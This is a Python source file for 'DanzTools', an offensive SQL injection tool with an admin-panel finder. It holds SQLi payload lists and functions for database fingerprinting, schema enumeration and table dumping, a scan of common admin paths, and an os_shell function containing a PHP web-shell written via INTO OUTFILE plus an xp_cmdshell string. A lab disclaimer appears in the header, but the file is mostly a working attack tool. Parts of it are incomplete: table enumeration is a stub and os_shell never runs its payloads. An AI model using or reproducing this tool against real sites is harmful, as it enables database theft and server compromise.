#!/usr/bin/env python3
# DanzTools - Automated SQL Injection & Admin Panel Finder
# For educational & authorized testing only

import requests
import sys
import time
import re
import argparse
from urllib.parse import urlparse, parse_qs, urlencode

# ========== CONFIG ==========
VERSION = "1.0 DARK"
BANNER = f"""
╔══════════════════════════════════════╗
║  🐀 DANZTOOLS v{VERSION} 🐀          ║
║  Automated SQLi + Admin Tools        ║
║  For Lab / Authorized Testing Only   ║
╚══════════════════════════════════════╝
"""

# ========== PAYLOADS ==========
ERROR_BASED_PAYLOADS = [
    "'",
    "\"",
    "' OR '1'='1",
    "' OR '1'='1'-- -",
    "' UNION SELECT NULL-- -",
    "' AND SLEEP(5)-- -",
    "\" AND SLEEP(5)-- -",
    "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -"
]

UNION_PAYLOADS = [
    "' UNION SELECT {}-- -",
    "\" UNION SELECT {}-- -",
    "' UNION ALL SELECT {}-- -"
]

# ========== DETECTION ==========
def is_vulnerable(url, param, method="GET"):
    """Check if parameter is vulnerable to SQL injection"""
    original_response = send_request(url, param, "1", method)
    
    for payload in ERROR_BASED_PAYLOADS[:3]:  # Quick test
        test_url = inject_payload(url, param, payload, method)
        try:
            response = send_request_raw(test_url, method)
            
            # Common SQL error patterns
            sql_errors = [
                "sql syntax", "mysql_fetch", "ora-", "postgresql error",
                "unclosed quotation mark", "microsoft ole db", "odbc driver",
                "warning: mysql", "division by zero", "unknown column"
            ]
            
            for error in sql_errors:
                if error.lower() in response.text.lower():
                    return True, "error_based"
                    
            if "SLEEP(5)" in payload and response.elapsed.total_seconds() > 4:
                return True, "time_based"
                
        except:
            pass
    return False, None

# ========== CORE FUNCTIONS ==========
def detect_database(url, param, method):
    """Detect database type"""
    print("[*] Detecting database...")
    
    checks = {
        "MySQL": ["version()", "user()", "database()"],
        "MSSQL": ["@@version", "db_name()", "suser_name()"],
        "PostgreSQL": ["version()", "current_user", "current_database()"],
        "Oracle": ["SELECT banner FROM v$version", "user FROM dual"]
    }
    
    for db_type, queries in checks.items():
        for query in queries:
            union_payload = f"' UNION SELECT {query}-- -"
            test_url = inject_payload(url, param, union_payload, method)
            response = send_request_raw(test_url, method)
            
            if any(x in response.text.lower() for x in [db_type.lower(), "oracle", "postgres"]):
                print(f"[+] Database detected: {db_type}")
                return db_type
    return "Unknown"

def enumerate_databases(url, param, method):
    """Get list of databases"""
    print("[*] Enumerating databases...")
    
    payloads = [
        "' UNION SELECT schema_name FROM information_schema.schemata-- -",
        "' UNION SELECT name FROM master..sysdatabases-- -",
        "' UNION SELECT datname FROM pg_database-- -"
    ]
    
    databases = []
    for payload in payloads:
        test_url = inject_payload(url, param, payload, method)
        response = send_request_raw(test_url, method)
        
        # Extract database names (simple regex)
        matches = re.findall(r'>([a-zA-Z0-9_]+)<', response.text)
        for match in matches[:10]:
            if match not in databases and len(match) > 2:
                databases.append(match)
    
    return databases

def dump_table(url, param, database, table, columns, method):
    """Dump data from table"""
    print(f"[*] Dumping {database}.{table}...")
    
    column_list = "*" if not columns else ", ".join(columns)
    payload = f"' UNION SELECT {column_list} FROM {database}.{table}-- -"
    
    test_url = inject_payload(url, param, payload, method)
    response = send_request_raw(test_url, method)
    
    # Extract data
    data = re.findall(r'>([^<]+)<', response.text)
    
    print(f"[+] Found {len(data)} entries")
    for i, item in enumerate(data[:50]):  # Limit to 50
        print(f"  [{i}] {item}")
    
    return data

def find_admin_panel(url):
    """Find admin login panel common paths"""
    print("[*] Scanning for admin panel...")
    
    admin_paths = [
        "admin", "login", "admin/login", "administrator", "admin.php",
        "login.php", "admin/login.php", "cp", "cpanel", "admincp",
        "wp-admin", "dashboard", "admin/dashboard", "manager"
    ]
    
    found = []
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    
    for path in admin_paths:
        test_url = f"{base}/{path}"
        try:
            r = requests.get(test_url, timeout=5)
            if r.status_code == 200:
                print(f"[+] Found: {test_url}")
                found.append(test_url)
        except:
            pass
    
    return found

def os_shell(url, param, method):
    """Attempt OS command execution via SQLi"""
    print("[*] Attempting OS shell...")
    
    commands = {
        "MySQL": "SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'",
        "MSSQL": "exec xp_cmdshell '{}'",
        "PostgreSQL": "COPY (SELECT '{}') TO '/tmp/shell.php'"
    }
    
    # You need to adjust based on detected DB
    print("[!] OS shell depends on database configuration & privileges")
    print("[*] Try: --os-shell --db-type mysql")

# ========== HELPER FUNCTIONS ==========
def send_request(url, param, value, method="GET"):
    """Send request and return response"""
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    params[param] = value
    
    new_query = urlencode(params, doseq=True)
    new_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
    
    if method.upper() == "GET":
        return requests.get(new_url, timeout=10)
    else:
        return requests.post(parsed.geturl(), data={param: value}, timeout=10)

def send_request_raw(url, method="GET"):
    if method.upper() == "GET":
        return requests.get(url, timeout=10)
    else:
        return requests.post(url, timeout=10)

def inject_payload(url, param, payload, method="GET"):
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    params[param] = payload
    
    new_query = urlencode(params, doseq=True)
    return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

# ========== MAIN ==========
def main():
    print(BANNER)
    
    parser = argparse.ArgumentParser(description="DanzTools - SQL Injection & Admin Tools")
    parser.add_argument("-u", "--url", help="Target URL")
    parser.add_argument("--dbs", action="store_true", help="Enumerate databases")
    parser.add_argument("-D", "--database", help="Database name")
    parser.add_argument("--tables", action="store_true", help="Get tables from database")
    parser.add_argument("-T", "--table", help="Table name")
    parser.add_argument("-C", "--columns", help="Column names (comma separated)")
    parser.add_argument("--dump", action="store_true", help="Dump data")
    parser.add_argument("--admin-finder", action="store_true", help="Find admin panel")
    parser.add_argument("--os-shell", action="store_true", help="Attempt OS shell")
    parser.add_argument("--param", default="id", help="Parameter to test (default: id)")
    parser.add_argument("--method", default="GET", help="HTTP method (GET/POST)")
    
    args = parser.parse_args()
    
    if not args.url:
        print("[!] Usage: python danztools.py -u http://target.com/page?id=1 --dbs")
        print("\nExamples:")
        print("  python danztools.py -u \"http://site.com/page?id=1\" --dbs")
        print("  python danztools.py -u \"http://site.com/page?id=1\" -D database --tables")
        print("  python danztools.py -u \"http://site.com/admin.php\" --admin-finder")
        print("  python danztools.py -u \"http://site.com/page?id=1\" --os-shell")
        return
    
    # Check vulnerability first
    vuln, vuln_type = is_vulnerable(args.url, args.param, args.method)
    
    if not vuln:
        print("[-] Target doesn't appear vulnerable to SQL injection")
        print("[*] Trying admin finder mode instead...")
        find_admin_panel(args.url)
        return
    
    print(f"[+] Target is vulnerable! (Type: {vuln_type})")
    
    # Detect database
    db_type = detect_database(args.url, args.param, args.method)
    print(f"[+] Database: {db_type}")
    
    # Commands
    if args.dbs:
        databases = enumerate_databases(args.url, args.param, args.method)
        print("[+] Databases found:")
        for db in databases:
            print(f"  - {db}")
    
    elif args.database and args.tables:
        print(f"[*] Enumerating tables in {args.database}...")
        # Table enumeration logic here
        pass
    
    elif args.database and args.table and args.dump:
        dump_table(args.url, args.param, args.database, args.table, 
                  args.columns.split(",") if args.columns else None, args.method)
    
    elif args.admin_finder:
        find_admin_panel(args.url)
    
    elif args.os_shell:
        os_shell(args.url, args.param, args.method)
    
    else:
        print("[*] No action specified. Try --dbs, --admin-finder, or --os-shell")

if __name__ == "__main__":
    main()
